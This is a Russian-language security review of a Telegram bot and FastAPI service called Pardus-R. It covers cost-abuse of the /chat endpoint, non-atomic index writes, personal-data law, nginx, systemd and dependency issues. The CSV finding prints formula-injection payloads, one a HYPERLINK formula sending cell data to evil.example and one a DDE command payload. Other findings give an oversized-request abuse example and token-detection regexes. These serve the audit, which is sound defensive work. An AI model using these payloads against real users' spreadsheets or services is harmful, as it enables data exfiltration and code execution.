# Ревью инфраструктуры и безопасности — infra-security-reviewer

Дата: 2026-12-03. Объект: локальная копия `C:\Users\jpel4\pardus-rebuild` (не git-репозиторий) + клон `https://github.com/julipel/Pardus-R_rag_bot.git`.
Режим: только чтение. Все эксперименты — во временной папке `...\scratchpad\infra\` (скрипты `scripts\*.py`, временные БД `data*\`).
API запускался с заглушкой модели (подмена `create_app`, без ключа OpenAI) на `127.0.0.1:8012`, после проверки остановлен.

## Краткое резюме

Код аккуратный, явных RCE/SQL-инъекций нет (SQL параметризован, виджет экранирует HTML, админ-проверка «fail closed»).
Но к публичному запуску **не готова обвязка**: `/chat` — открытый прокси к платному OpenAI без единого лимита
(CORS `*`, нет rate limit, кеш обходится добавлением одного символа), nginx без TLS/лимитов, юниты systemd без харденинга,
персональные данные (Telegram ID, username, тексты вопросов, возможны данные пациентов) хранятся бессрочно на сервере в ЕС
без политики и с передачей текстов в OpenAI (США). Индекс эмбеддингов пишется неатомарно — порча подтверждена запуском.
Отдельно: **README велит клонировать GitHub-репозиторий, в котором лежит совсем другой (старый) код** — по инструкции
этот проект развернуть нельзя. Секретов в истории git не найдено. `pip-audit` уязвимостей не нашёл, но зависимости не запинены
(уже ставятся openai 3.x и starlette 1.x).

Итог по критичности: CRITICAL — 2, HIGH — 6, MEDIUM — 8, LOW — 5.

---

## Находки

### [CRITICAL] /chat — открытый прокси к платному OpenAI: нет rate limit, CORS `*`, кеш обходится одним символом
Файл: pardus/api.py:44, pardus/api.py:79-90, pardus/storage.py:39-40, deploy/nginx-pardus.conf:7-13
Что не так:
- `allow_origins=["*"]` — любой сайт может встроить ваш виджет/вызывать `/chat` из браузеров своих посетителей; прямые вызовы (curl, скрипт) CORS вообще не ограничивает.
- Нет лимитов ни в nginx (`limit_req`/`limit_conn`), ни в приложении (на IP, на session_id, в сутки), нет капчи/подписи запроса, нет дневного бюджета.
- `session_id` генерирует и присылает клиент — по нему ограничивать нельзя, только по IP.
- Кеш нормализует только регистр, «ё», пробелы и `?!.` по краям; любое другое изменение (` 1`, запятая, `\u200b`) — промах кеша → новый платный вызов эмбеддинга и чата.
- `needs_device`-ответы бесплатны, но всё остальное — вызов модели с `max_completion_tokens=900`.
Как воспроизвести / доказательство (`scripts\client.py`, заглушка считает вызовы модели):
```
'Сколько весит Пардус-Р?'        200 from_cache= False {'chat': 1, 'embed': 7}
'Сколько весит Пардус-Р?'        200 from_cache= True  {'chat': 1, ...}
'сколько  ВЕСИТ пардус-р'        200 from_cache= True  {'chat': 1, ...}
'Сколько весит Пардус-Р? 1'      200 from_cache= False {'chat': 2, 'embed': 8}
'Сколько весит, Пардус-Р?'       200 from_cache= False {'chat': 3, 'embed': 9}
'Сколько весит Пардус-Р?\u200b'  200 from_cache= False {'chat': 4, 'embed': 10}
OPTIONS /chat, Origin: https://evil.example → access-control-allow-origin: *
```
Размер запроса измерен на реальной базе (`scripts\dump_prompts.py` + tiktoken o200k_base, 31 вопрос из eval, BM25-поиск, top_k=6):

| Сценарий | Входных токенов |
|---|---|
| системный промпт | 508 |
| вопрос про один аппарат (медиана / макс) | ~2 800 / 3 630 |
| общий (детектор/ПО) медиана | ~1 700 |
| сравнение двух аппаратов | 4 400–4 650 |
| худший: вопрос 2000 символов + сравнение | 5 008 |

Стоимость (модель по умолчанию в `config.py` — gpt-4.1-mini; прайс OpenAI на моё знание: $0,40 / 1M вход, $1,60 / 1M выход; эмбеддинг text-embedding-3-small $0,02 / 1M — пренебрежимо). Атакующий просит «подробно перечисли всё» → выход близок к 900 токенам.
- типичный запрос: 2 800 × 0,40 + 900 × 1,60 ≈ **$0,0026**; худший: 5 000 вх. + 900 вых. ≈ **$0,0034**
  (prompt caching OpenAI может срезать часть входа при одинаковом контексте, выход не дешевеет — оценка ~$0,0019).
- 1 запрос/с × 86 400 ≈ **$220–300 в сутки (~$7–9 тыс. в месяц)**; 5 запросов/с ≈ $1 100–1 500 в сутки.
- В `env.example` указана `MODEL_NAME=gpt-6-luna` — её цену я не знаю; формула: `$/сутки = rps × 86400 × (Tin×Pin + Tout×Pout) / 1e6`. Для reasoning-модели `max_completion_tokens` включает скрытые токены рассуждения — выход будет упираться в 900 почти всегда.
- Реальный потолок сейчас задаёт пул потоков `asyncio.to_thread` = min(32, nCPU+4). Замер (`scripts\flood.py`, задержка модели 2 с, 60 параллельных запросов, 16 CPU): обработка ~16–20 одновременно, медианная задержка 5,3 с. На VPS с 2 vCPU — 6 слотов: при ответе модели ~8 с это ~0,75 rps ≈ **$165–220 в сутки** от одного скрипта и одновременно полный отказ в обслуживании для настоящих пользователей (очередь > `proxy_read_timeout 90s` → 504).
Как исправить:
1. nginx: `limit_req_zone $binary_remote_addr zone=chat:10m rate=6r/m;` + `limit_req zone=chat burst=5 nodelay;` и `limit_conn perip 3` только на `location = /chat` (конфиг ниже).
2. Приложение: лимит по IP (из `X-Forwarded-For`, uvicorn уже доверяет 127.0.0.1) — напр. 30 вопросов/час, 100/сутки; для Telegram — по `user.id` (напр. 20/час).
3. Глобальный дневной бюджет (circuit breaker): считать `usage.prompt_tokens/completion_tokens` из ответа OpenAI в SQLite, при превышении порога ($5–10/сутки) — отвечать «сервис временно недоступен» и слать алерт админу в Telegram.
4. CORS — только реальные домены сайта(ов) с виджетом, `allow_headers=["Content-Type"]`, `allow_methods=["POST"]`.
5. В OpenAI: отдельный проект с отдельным ключом, месячный budget limit и email-alert на 50/80 %, лимиты RPM/TPM на проект.
6. Уменьшить `MAX_TOKENS` до 500–600 (ответы должны быть короткими по промпту), `message.max_length` — до 500–800 символов.
7. Нормализация кеша: убрать все не буквенно-цифровые символы и невидимые (`\u200b` и пр.) перед хешированием — это не защита от атаки, но поднимет hit-rate.
8. Опционально: Cloudflare Turnstile / hCaptcha токен в виджете после N вопросов с IP.
Уверенность: подтверждено запуском (обход кеша, CORS, потолок параллелизма); стоимость — расчёт по измеренным токенам.

### [CRITICAL] README разворачивает другой код: репозиторий на GitHub не совпадает с локальной копией
Файл: README.md (раздел «Запуск на сервере»), git clone https://github.com/julipel/Pardus-R_rag_bot.git
Что не так: в репозитории (HEAD `442fb07`, 2026-10-20, ветки `main` + 4 ветки `cursor/*`) лежит старая плоская версия: `main.py, api.py, rag.py, telegram_bot.py, cache.py, db_logger.py, embeddings.py, reindex.py, Procfile, docs/*.md` — нет пакета `pardus/`, нет `deploy/`, `scripts/`, `knowledge/`, `sources.yaml`, `tests/`. Команды README (`python -m scripts.build_index`, `cp deploy/*.service`, `uvicorn pardus.api:app`) на сервере упадут, а если кто-то «починит» руками — в прод уйдёт непроверенный старый код. Всё, что проверено в этом ревью и другими ревьюерами, к репозиторию отношения пока не имеет.
Как воспроизвести / доказательство: `git clone` (полный), `git ls-files | grep -vE '^(docs|portfolio-site)/'` → `.gitignore Procfile README.md api.py cache.py config.py db_logger.py embeddings.py env.example main.py rag.py reindex.py requirements.txt runtime.txt static/widget.html static/widget.js telegram_bot.py`.
Как исправить: сделать локальную копию git-репозиторием, закоммитить в новую ветку, проверить `git status` на отсутствие `.env`, `data/`, `sources/*.pdf`, слить в `main`; на сервер ставить конкретный тег/коммит (`git checkout v2.0.0`), а не «что сейчас в main». Ветки `cursor/*` (портфолио-сайт) — вынести или удалить, если не нужны.
Уверенность: подтверждено запуском.

### [HIGH] Неатомарная запись индекса эмбеддингов: другой процесс читает обрезанный/несогласованный индекс
Файл: pardus/search.py:381-386 (`np.save` и `meta.json.write_text` поверх живых файлов), pardus/factory.py:36-38, pardus/factory.py:45-50
Что не так: `embeddings.npy` и `meta.json` перезаписываются на месте, по очереди, без блокировки. Писатели: `scripts.build_index`, `/reindex` в боте, и **оба сервиса при старте**, если индекс «устарел» (после `git pull` с новыми chunks оба процесса стартуют одновременно и одновременно пересобирают — двойная оплата и гонка). Читатель (`SearchIndex.load` при старте другого процесса) может получить: обрезанный JSON → исключение в `create_app` → сервис не стартует; обрезанный npy; или `meta` от одной версии и матрицу от другой → при каждом поиске `IndexError` на `sim[~mask]` до рестарта.
Как воспроизвести / доказательство (`scripts\index_race.py`: писатель 20 с пересобирает индекс то из 336, то из 300 фрагментов; 3 читателя):
```
reader: {'ok': 37, 'bm25-only': 33} errors: {'EOFError: No data left in file': 2, 'RuntimeError: emb rows 300 != chunks 336': 2}
reader: {'ok': 38, 'bm25-only': 34} errors: {'RuntimeError: emb rows 300 != chunks 336': 1}
reader: {'ok': 39, 'bm25-only': 35} errors: {'ValueError: Failed to read all data for array. Expected (336, 3072) ...'}
(первый прогон) errors: {'JSONDecodeError: Expecting value: line 1 column 1 (char 0)': 1}
```
Как исправить: писать в одну временную директорию `index_dir/.tmp-<version>/` (`embeddings.npy` + `meta.json`, `fsync`), затем `os.replace` указателя (напр. `current.json` → имя версии) — одна атомарная операция; хранить в `meta.json` и проверять `emb.shape[0] == len(ids)`; межпроцессная блокировка `fcntl.flock(index_dir/".lock")` на время сборки; **в сервисах при старте не пересобирать**, а работать в режиме BM25 и писать WARNING — пересборка только скриптом при деплое.
Уверенность: подтверждено запуском.

### [HIGH] /reindex в боте не обновляет API; нет защиты от параллельного запуска
Файл: pardus/bot.py:136-146, pardus/factory.py:45-50
Что не так:
- `reindex()` меняет индекс только в памяти процесса бота. Процесс API продолжает отвечать по старому индексу/старым `chunks.jsonl` (и пишет в общий кеш ключи со старой версией) до рестарта — админ видит «Готово», а виджет работает по старой базе.
- Два админа (или двойное нажатие) → две сборки одновременно в двух потоках → та же неатомарная запись файлов (см. выше), двойная оплата.
- `app.index` и `app.assistant.index` переназначаются двумя операциями — между ними параллельный запрос может пойти по старому индексу (безвредно, но кеш сбрасывается после, а не атомарно).
- Бот не блокируется: сборка в `asyncio.to_thread`, но так как обработка апдейтов последовательная (см. ниже), остальные пользователи ждут, пока админ не получит ответ (~5–20 с на 6 батчей эмбеддингов).
- Стоимость: 336 фрагментов ≈ 150 тыс. токенов (cl100k) ≈ **$0,003** за запуск — дёшево, злоупотребление не опасно по деньгам.
- Ошибка показывается админу как `f"Ошибка переиндексации: {e}"` — текст исключения OpenAI (допустимо, т.к. только админам).
Как исправить: `asyncio.Lock` в боте + файловая блокировка; после сборки — сигнал API перечитать индекс (напр. API при каждом запросе раз в 30 с сверяет `mtime` указателя версии) или честно писать «перезапустите pardus-api»; лучше убрать `/reindex` и пересобирать только при деплое скриптом.
Уверенность: по чтению кода (стоимость — расчёт tiktoken).

### [HIGH] Персональные данные: бессрочное хранение, нет уведомления, локализация 152-ФЗ, передача в США
Файл: pardus/storage.py:21-34, pardus/bot.py:169-173, pardus/api.py:93-97
Что не так:
- В `logs` бессрочно хранятся: Telegram `user_id` и `username`, полный текст вопроса и ответа, `session_id` виджета. IP в SQLite нет, но есть в nginx `access.log` и в access-логе uvicorn в journald (uvicorn по умолчанию доверяет `X-Forwarded-For` от 127.0.0.1 и пишет реальный IP клиента).
- Пользователи — врачи; в свободный вопрос легко попадёт «пациент Иванов, 5 лет, …» — это уже **специальная категория (сведения о здоровье, ст. 10 152-ФЗ)**, требующая письменного согласия.
- Нет ни политики обработки ПДн, ни согласия/уведомления в `/start` и в виджете, ни срока хранения, ни механизма удаления по запросу субъекта.
- **152-ФЗ, ст. 18 ч. 5 (локализация):** при сборе ПДн граждан РФ запись, систематизация, накопление и хранение должны вестись в БД на территории РФ. Единственная БД — на VPS в Финляндии → нарушение, если оператор (разработчик/ООО) — российское лицо. Финляндия — участник Конвенции 108 («адекватная» страна) — это облегчает трансграничную передачу, но **не снимает требование первичной БД в РФ**.
- Трансграничная передача: тексты вопросов уходят в OpenAI (США — не «адекватная» страна); с 01.03.2023 требуется уведомление Роскомнадзора о трансграничной передаче (ст. 12) и общее уведомление об обработке (ст. 22). Ответственность — ст. 13.11 КоАП (за локализацию — до 6 млн ₽, повторно до 18 млн ₽ по редакции 2025 г.; уточнить у юриста).
- **GDPR**: сам факт сервера в ЕС не делает российского оператора, ориентированного на пользователей из РФ, субъектом GDPR (ст. 3); но хостер — обработчик в ЕС, и если сервисом начнут пользоваться из ЕС — GDPR применяется (нужны правовое основание, DPA с OpenAI, SCC на передачу в США). Telegram ID в OpenAI не уходит — хорошо.
Как исправить (минимум):
1. Не хранить `username`; `user_id`/`session_id` — псевдонимизировать `HMAC-SHA256(secret_pepper, id)[:16]` (pepper в `.env`), этого хватает для «уникальных пользователей» и лимитов.
2. Срок хранения: тексты вопросов/ответов — 90 дней, агрегаты (счётчики по дням/аппаратам) — бессрочно; ежесуточная задача `DELETE FROM logs WHERE ts < datetime('now','-90 days')` + `VACUUM` раз в неделю; nginx-логи — анонимизация IP (обнулить последний октет, конфиг ниже) и ротация 14 дней; journald — `MaxRetentionSec=14day`.
3. В `/start` и в шапке виджета — короткое уведомление: «Не вводите персональные данные пациентов. Вопросы обрабатываются сервисом OpenAI (США) и хранятся 90 дней», ссылка на политику.
4. Простой фильтр перед отправкой в OpenAI/логом: маскировать ФИО-подобные шаблоны, телефоны, СНИЛС, даты рождения.
5. Юридически: либо перенести БД журнала в РФ (российский VPS — самый простой путь; LLM-запросы тогда уходят из РФ, что тоже надо оформить), либо не собирать идентифицирующие ПДн вообще (анонимные вопросы без ID) — тогда 152-ФЗ практически не применяется. Решение — с юристом.
Уверенность: по чтению кода (правовая часть — оценка, не юридическое заключение).

### [HIGH] nginx: нет TLS/HSTS, лимитов, заголовков; /docs и /openapi.json открыты наружу
Файл: deploy/nginx-pardus.conf:3-13, pardus/api.py:43
Что не так: только `listen 80`; HTTPS появится лишь если certbot допишет блок сам (без HSTS, без редиректа-проверки). Нет `limit_req`/`limit_conn`, нет `client_max_body_size` (дефолт 1 МБ — см. находку про session_id), нет заголовков безопасности, `server_tokens` не выключен. FastAPI по умолчанию публикует `/docs`, `/redoc`, `/openapi.json` — схема API со всеми полями (`force_device` и пр.) доступна любому; Swagger UI грузит JS с CDN.
Как воспроизвести / доказательство: на стенде `/docs -> 200`, `/openapi.json -> 200`, `/redoc -> 200`; заголовок `server: uvicorn`.
Как исправить: `FastAPI(..., docs_url=None, redoc_url=None, openapi_url=None)` в проде (или по env `ENABLE_DOCS`); `--no-server-header` у uvicorn; готовый конфиг nginx — в конце отчёта.
Уверенность: подтверждено запуском (эндпоинты); nginx — по чтению.

### [HIGH] Юниты systemd без харденинга и без EnvironmentFile; .env с правами 644
Файл: deploy/pardus-api.service, deploy/pardus-bot.service, README.md («cp env.example .env»), pardus/config.py:13
Что не так: процессы работают с полным доступом к ФС пользователя `pardus` (могут переписать свой код в `/opt/pardus`, venv, `.env`), без `NoNewPrivileges`, `ProtectSystem`, `PrivateTmp`, без ограничений памяти и семейств сокетов. `.env` создаётся с umask 022 → `-rw-r--r--`, читается всеми локальными пользователями, если домашний каталог доступен (на Ubuntu ≥ 21.04 `HOME_MODE 0750`, но `/opt/pardus` может быть создан иначе). `load_dotenv(override=True)` — `.env` перебивает переменные из юнита, т.е. нельзя переопределить настройку через `Environment=`. `Restart=always` + `RestartSec=5` без `StartLimit*` — бесконечный crash-loop (с утечкой токена в журнал, см. ниже).
Как исправить: `chmod 600 .env` (`install -m 600 -o pardus env.example .env`), лучше — `/etc/pardus/pardus.env` `root:pardus 0640` + `EnvironmentFile=`; код и venv — владелец `root`, сервис пишет только в `data/`; `load_dotenv(override=False)`. Готовые юниты — в конце.
Уверенность: по чтению кода.

### [HIGH] Зависимости не запинены: уже ставятся мажорные версии, которых автор не ожидал
Файл: requirements.txt:2-12
Что не так: только нижние границы (`>=`). В проектном venv установились `openai 3.63.0` (автор писал под 1.x; 3.x сменил транспорт на `httpx2`), `starlette 1.10.0`, `fastapi 0.165.1`, `numpy 2.5.5`, `python-telegram-bot 22.8`. Сегодня совместимо (тесты автора проходят на заглушке), но любой `pip install` на сервере через месяц соберёт другой набор — непроверенный, без хешей (supply chain). `pytest` в рантайм-зависимостях.
Как воспроизвести / доказательство: `pip-audit -r requirements.txt` → `No known vulnerabilities found`; `pip-audit -r freeze.txt --no-deps` (36 пакетов из проектного venv) → `No known vulnerabilities found`. Уязвимостей на 2026-12-03 нет; проблема — воспроизводимость.
Как исправить: `requirements.in` (верхние границы мажоров: `openai>=3.60,<4`, `fastapi<0.166`, `python-telegram-bot>=22,<23`, …) → `pip-compile --generate-hashes -o requirements.lock` (или `uv pip compile --generate-hashes`); на сервере `pip install --require-hashes -r requirements.lock`; `requirements-dev.txt` для pytest/pip-audit; `pip-audit -r requirements.lock` в CI/перед деплоем; Dependabot на репозиторий.
Уверенность: подтверждено запуском (pip-audit, версии).

### [MEDIUM] Отказ в обслуживании Telegram-бота: апдейты обрабатываются строго по одному
Файл: pardus/bot.py:213, pardus/bot.py:225
Что не так: `Application.builder()` без `.concurrent_updates(...)` → PTB 22 обрабатывает апдейты последовательно (`max_concurrent_updates=1`). Каждый вопрос держит очередь 3–15 с (ответ модели). Один пользователь, отправивший 20 сообщений, блокирует бота для всех на минуты; лимитов на пользователя нет. Стоимость через бота ограничена (~0,1–0,3 rps ≈ $25–75/сутки при непрерывной атаке), но и это без бюджета.
Как исправить: `.concurrent_updates(8)` (обработчики потокобезопасны: SQLite под `threading.Lock`, `user_data` per-user) + per-user лимит (напр. не больше 1 вопроса в обработке на пользователя и 20/час) + общий дневной бюджет.
Уверенность: по чтению кода (дефолт PTB проверен в `_applicationbuilder.py:217`).

### [MEDIUM] Токен бота попадает в journald при отозванном/неверном токене
Файл: pardus/bot.py:225 (`run_polling` без обработки), deploy/pardus-bot.service:11
Что не так: подавление `httpx` до WARNING (bot.py:207) работает — URL с токеном на INFO не логируется (проверено). Но если токен отозван (BotFather /revoke, утечка), PTB бросает `InvalidToken("The token `<полный токен>` was rejected by the server.")`, исключение не перехвачено → traceback со **всем токеном** уходит в stderr → journald, и при `Restart=always` повторяется каждые 5 с бесконечно. Также если кто-то уберёт строку 207 или запустит бота иначе — httpx на INFO пишет `POST https://api.telegram.org/bot<токен>/getUpdates` на каждый long-poll.
Как воспроизвести / доказательство (`scripts\tg_token_log.py`, локальный мок Telegram API, отвечающий 401):
```
default logging:  LEAK: httpx INFO HTTP Request: POST http://127.0.0.1:8019/bot1234***(full token)/getMe ...
с httpx=WARNING:  lines with token: 0
traceback:        TRACEBACK has token: True
                  telegram.error.InvalidToken: The token `1234***` was rejected by the server.
```
Как исправить: обернуть `main()`: `except InvalidToken: log.error("Telegram отклонил токен"); sys.exit(78)` (без текста исключения); в юните `RestartPreventExitStatus=78` и `StartLimitIntervalSec=300`/`StartLimitBurst=5`; глобальный `logging.Filter`, вырезающий `bot\d+:[\w-]+` и `sk-[\w-]+` из всех сообщений; ограничить доступ к журналу (группа `systemd-journal` / `adm` — только админы).
Уверенность: подтверждено запуском.

### [MEDIUM] SQLite: rollback-журнал, нет WAL, busy_timeout 5 с по умолчанию, два процесса — один файл
Файл: pardus/storage.py:49-51, pardus/storage.py:65-75
Что не так: `journal_mode=delete`, `busy_timeout=5000` (дефолт Python). Бот и API пишут в один файл; читатели блокируют писателей и наоборот. Любая долгая транзакция (ручной `sqlite3` админа, `cache_clear` на большом кеше, бэкап через `.dump`, будущий `VACUUM`) > 5 с даёт `sqlite3.OperationalError: database is locked` → в API `storage.log` падает **после** оплаченного ответа модели → 500 пользователю, ответ потерян; в боте — исключение после отправки ответа (запись в журнал потеряна). `cache_set` при каждой записи выполняет `DELETE ... NOT IN (SELECT ... ORDER BY created_at LIMIT 2000)` — сортировка всего кеша на каждую запись под блокировкой (заметно медленно в стресс-тесте).
Как воспроизвести / доказательство (`scripts\sqlite_race.py` — два процесса «bot» и «api», по 4 потока, каждый 150 × `log`+`cache_set`, периодически `stats`/`export_csv`, класс `Storage` проекта как есть; `scripts\sqlite_locker.py` — транзакция `BEGIN IMMEDIATE`, удерживаемая 7 с):
```
bot journal_mode= delete busy_timeout= 5000
bot ok= 599 errors= 1 {'database is locked'} sec=21.0
api ok= 599 errors= 1 {'database is locked'} sec=23.7
integrity_check = ok, записей в logs 1199 из 1200 (одна запись журнала потеряна)
--- с удержанием блокировки 7 с
api3 ok= 11 errors= 1 {'database is locked'} sec=9.0
```
Файл не портится (integrity ok), но записи теряются уже при умеренной конкуренции, а в API это исключение превращается в 500 после оплаченного ответа модели. (Первый прогон с 1 500 итерациями не завершился за 15 мин — так медленно работает `cache_set` с пересортировкой кеша на каждую запись.)
Как исправить: при открытии `PRAGMA journal_mode=WAL; PRAGMA synchronous=NORMAL; PRAGMA busy_timeout=15000;`; `storage.log` в API/боте обернуть в `try/except` с логированием (ответ пользователю важнее журнала); чистку кеша делать раз в N записей или по `created_at < now-30d`; бэкап — только через `sqlite3 .backup`/`VACUUM INTO` (онлайн-бэкап, не копированием файла).
Уверенность: см. доказательство.

### [MEDIUM] CSV-экспорт /logs: formula injection в Excel
Файл: pardus/storage.py:110-119
Что не так: значения пишутся как есть. Вопрос пользователя (и `session_id` виджета, который полностью задаёт клиент) вида `=HYPERLINK(...)`, `+cmd|...`, `-2+3`, `@SUM(...)`, `\t=`, `\r=` при открытии CSV в Excel/LibreOffice исполняется как формула (кавычки CSV не мешают). README прямо предлагает открывать в Excel (BOM добавлен ради этого). Цель атаки — администратор: эксфильтрация соседних ячеек через HYPERLINK/WEBSERVICE, DDE в старых Excel.
Как воспроизвести / доказательство (`scripts\csv_inj.py` на временной БД, затем парсинг сгенерированного CSV):
```
user_id='=1+2' username='@evil' question='=HYPERLINK("http://evil.example/?d="&A1;"Нажмите")'
user_id='=1+2' username='@evil' question="+cmd|' /C calc'!A0"
question='-2+3'   question='@SUM(1+1)'   question='\t=1+1'   question='\r=1+1'
```
Как исправить: для каждой строковой ячейки: если начинается с `= + - @ \t \r` (и `\n`, полноширинных `＝＋－＠`) — префикс `'`; дополнительно ограничить `session_id` (см. ниже).
Уверенность: подтверждено запуском.

### [MEDIUM] Неограниченный session_id: 5 МБ мусора на запрос в БД и в ответе
Файл: pardus/api.py:49, pardus/api.py:87, pardus/api.py:93-94
Что не так: `message` ограничен 2000 символами, а `session_id: Optional[str]` — нет. Uvicorn тело не ограничивает; nginx по умолчанию пропустит до 1 МБ на запрос. Каждый запрос (даже из кеша — бесплатно для атакующего) пишет `session_id` в `logs.user_id` → диск/БД растут, `/logs` CSV раздувается до размеров, которые Telegram не примет (50 МБ), `/stats` замедляется.
Как воспроизвести / доказательство: `POST /chat {"message":"Сколько весит Пардус-Р?","session_id":"S"*5_000_000}` → `200`, вернулся `session_id` длиной 5 000 000; `max(length(user_id))=5000000`, БД 5,03 МБ после одного запроса.
Как исправить: `session_id: Optional[str] = Field(None, pattern=r"^[0-9a-f-]{36}$")` (или max_length=64) и игнорировать невалидный (генерировать свой); `client_max_body_size 16k` для `/chat` в nginx.
Уверенность: подтверждено запуском.

### [MEDIUM] Тексты исключений возвращаются пользователю; ошибка эмбеддинга даёт 500
Файл: pardus/assistant.py:189-193, pardus/search.py:414-415, pardus/llm.py:27-29, pardus/llm.py:45
Что не так: `Answer(text=str(e))` показывает пользователю текст любого исключения из `chat`. `OpenAIClient.chat` оборачивает ошибки вызова в безопасные `LLMError`, но строка 45 (`r.choices[0]...`) вне `try` — `IndexError`/`AttributeError` (пустой `choices` при content-filter, изменения API openai 3.x) уйдут пользователю как есть. Эмбеддинг вопроса (`search.py:415`) вызывается вне `try` в `answer()` — `LLMError("Ошибка эмбеддингов: <текст OpenAI>")` → в API необработанное исключение → 500 (текст не утекает, но и ответа нет, и в журнал не пишется), в боте пользователь не получает ничего. Плюс сырой `str(e)` сохраняется в `logs.error`.
Как воспроизвести / доказательство: заглушка `chat` бросает `RuntimeError("secret internal detail /opt/pardus/.env sk-XXXX")` → `POST /chat` → `200 secret internal detail /opt/pardus/.env sk-XXXX` (в поле `answer`).
Как исправить: в `Assistant.answer` показывать пользователю `str(e)` только для `LLMError`, иначе — общий текст; перенести разбор ответа внутрь `try`; при сбое эмбеддинга запроса падать в BM25-only (`try/except` вокруг `self.embedder`), а не отдавать 500.
Уверенность: подтверждено запуском (заглушка); путь 500 — по чтению кода.

### [MEDIUM] /health раскрывает внутренние детали
Файл: pardus/api.py:111-121
Что не так: публично отдаются имя модели, версия индекса, размер кеша (`{"status":"ok","chunks":336,"index":"0c87924cb73c2e22","hybrid":true,"model":"gpt-4.1-mini","cache_size":0}`). Это помогает атакующему оценить стоимость и отследить изменения; `cache_size` выполняет `COUNT(*)` в общей БД на каждый запрос (дешёвый DoS-усилитель SQLite-блокировки).
Как исправить: наружу — только `{"status":"ok"}`; подробности — `location = /health` в nginx с `allow 127.0.0.1; deny all;` или отдельный `/health/details` по токену.
Уверенность: подтверждено запуском.

### [LOW] TELEGRAM_ADMIN_IDS: разделитель-пробел или «;» молча отключает всех админов
Файл: pardus/config.py:16-17, pardus/bot.py:74-75
Что не так: парсинг только по запятой. Проверка: `'123 456' -> {'123 456'}`, `'123;456' -> {'123;456'}`, `'@admin' -> {'@admin'}`, `' 123 ,abc' -> {'abc','123'}`, `'' -> set()`. Поведение безопасное (fail closed — никто не админ), но молчаливое: админ думает, что команды сломаны; не-админу команды тоже молча игнорируются.
Как исправить: делить по `[,;\s]+`, валидировать `int(...)`, при нечисловых — `log.warning`; при пустом наборе — `log.warning("Админы не заданы: /stats /logs /reindex отключены")` на старте.
Уверенность: подтверждено запуском (парсер).

### [LOW] Отредактированное сообщение роняет обработчик
Файл: pardus/bot.py:176-177
Что не так: `MessageHandler(filters.TEXT & ~filters.COMMAND)` пропускает `edited_message`, а `on_message` читает `update.message.text` → `AttributeError` (`update.message is None`), traceback в журнале на каждое редактирование.
Как воспроизвести / доказательство: `MessageHandler(...).check_update(Update(2, edited_message=m))` → `True`, `update.message is None`.
Как исправить: `filters.UpdateType.MESSAGE & filters.TEXT & ~filters.COMMAND` или `update.effective_message`.
Уверенность: подтверждено запуском (проверка фильтра).

### [LOW] Заголовки Server раскрывают ПО
Файл: deploy/pardus-api.service:10, deploy/nginx-pardus.conf
Что не так: `server: uvicorn` от приложения, nginx без `server_tokens off` отдаст версию.
Как исправить: `--no-server-header` в uvicorn, `server_tokens off;` в nginx.
Уверенность: подтверждено запуском (uvicorn).

### [LOW] Секретов в истории git не найдено (информационно)
Файл: — (клон https://github.com/julipel/Pardus-R_rag_bot.git, 26 коммитов, 6 веток)
Что не так: ничего. `git log -p --all` (1,2 МБ) проверен на `sk-…`, `\d{8,10}:AA…`, `ghp_`, `AKIA`, `AIza`, присваивания `*_KEY/TOKEN/SECRET/PASSWORD`, файлы `.env/.db/.sqlite/.csv/.log/.pem` в истории — только плейсхолдеры (`your_openai_api_key_here`, `TELEGRAM_ADMIN_IDS=123456789`). Висячих объектов нет. В истории есть автор-email `jpel4ai@gmail.com` и коммиты сторонних авторов — это нормально для публичного репозитория.
Как исправить: включить GitHub secret scanning + push protection; pre-commit `gitleaks`.
Уверенность: подтверждено запуском.

### [LOW] Бэкапа и процедуры отката нет
Файл: README.md (раздел «Обновление базы знаний»)
Что не так: процедура `git pull → build_index → restart` выполняется на живой системе без бэкапа, без фиксации версии, без отката; `build_index` пишет поверх индекса, которым ещё пользуются (см. гонку) и сбрасывает кеш до рестарта.
Как исправить — что бэкапить:
- `data/pardus.db` (журнал — ПДн! шифровать бэкап, хранить ≤ срока хранения) — `sqlite3 data/pardus.db ".backup /var/backups/pardus/pardus-$(date +%F).db"` ежесуточно, 14 копий;
- `.env` / `/etc/pardus/pardus.env` — в менеджер паролей, не в бэкап-архив открытым текстом;
- `data/index/` — не обязательно (воспроизводится за $0,003), но удобно для быстрого отката;
- конфиги `/etc/nginx/sites-available/pardus`, `/etc/systemd/system/pardus-*.service`.
Процедура обновления (в отдельный каталог релиза, атомарное переключение):
```bash
set -euo pipefail
REL=/opt/pardus/releases/$(date +%Y%m%d-%H%M); TAG=v2.0.1
sudo -u pardus sqlite3 /opt/pardus/shared/data/pardus.db ".backup /opt/pardus/shared/backup/pre-$TAG.db"
sudo git clone --branch "$TAG" --depth 1 https://github.com/julipel/Pardus-R_rag_bot.git "$REL"
sudo python3 -m venv "$REL/.venv" && sudo "$REL/.venv/bin/pip" install --require-hashes -r "$REL/requirements.lock"
sudo ln -s /opt/pardus/shared/data "$REL/data"
sudo -u pardus env $(sudo cat /etc/pardus/pardus.env | xargs) INDEX_DIR="$REL/data/index-$TAG" "$REL/.venv/bin/python" -m scripts.build_index
sudo -u pardus "$REL/.venv/bin/python" -m pytest -q "$REL/tests"
sudo ln -sfn "$REL" /opt/pardus/current            # атомарное переключение
sudo systemctl restart pardus-api pardus-bot
curl -fsS https://pardus.example.com/health
# откат: sudo ln -sfn /opt/pardus/releases/<предыдущий> /opt/pardus/current && sudo systemctl restart pardus-api pardus-bot
```
(Индекс версии лежит в своей папке `index-$TAG` — старый релиз продолжает работать со своим индексом, пока не переключились.)
Уверенность: по чтению кода.

---

## Чек-лист «до публичного запуска» (по приоритету)

1. [ ] Залить актуальный код в GitHub (сейчас там старая версия), деплоить по тегу.
2. [ ] Лимиты на стоимость: nginx `limit_req`/`limit_conn` на `/chat`; лимит по IP и по Telegram user_id в приложении; дневной бюджет/circuit breaker; отдельный проект+ключ OpenAI с budget limit и алертами.
3. [ ] CORS — только домены сайта; `MAX_TOKENS` ≤ 600; `message` ≤ 800 символов; `session_id` — UUID, ≤ 64 символа.
4. [ ] TLS + HSTS + заголовки + `client_max_body_size` (конфиг ниже); закрыть `/docs`, `/redoc`, `/openapi.json`; `/health` — минимальный.
5. [ ] ПДн: решение с юристом (локализация БД в РФ или полностью анонимный журнал); уведомление в `/start` и виджете «не вводите данные пациентов»; удалить `username`, HMAC вместо ID; срок хранения 90 дней + ежедневная чистка; анонимизация IP в nginx; уведомления РКН при необходимости.
6. [ ] `.env` → `/etc/pardus/pardus.env` 0640 root:pardus, `EnvironmentFile=`; `override=False` в `load_dotenv`.
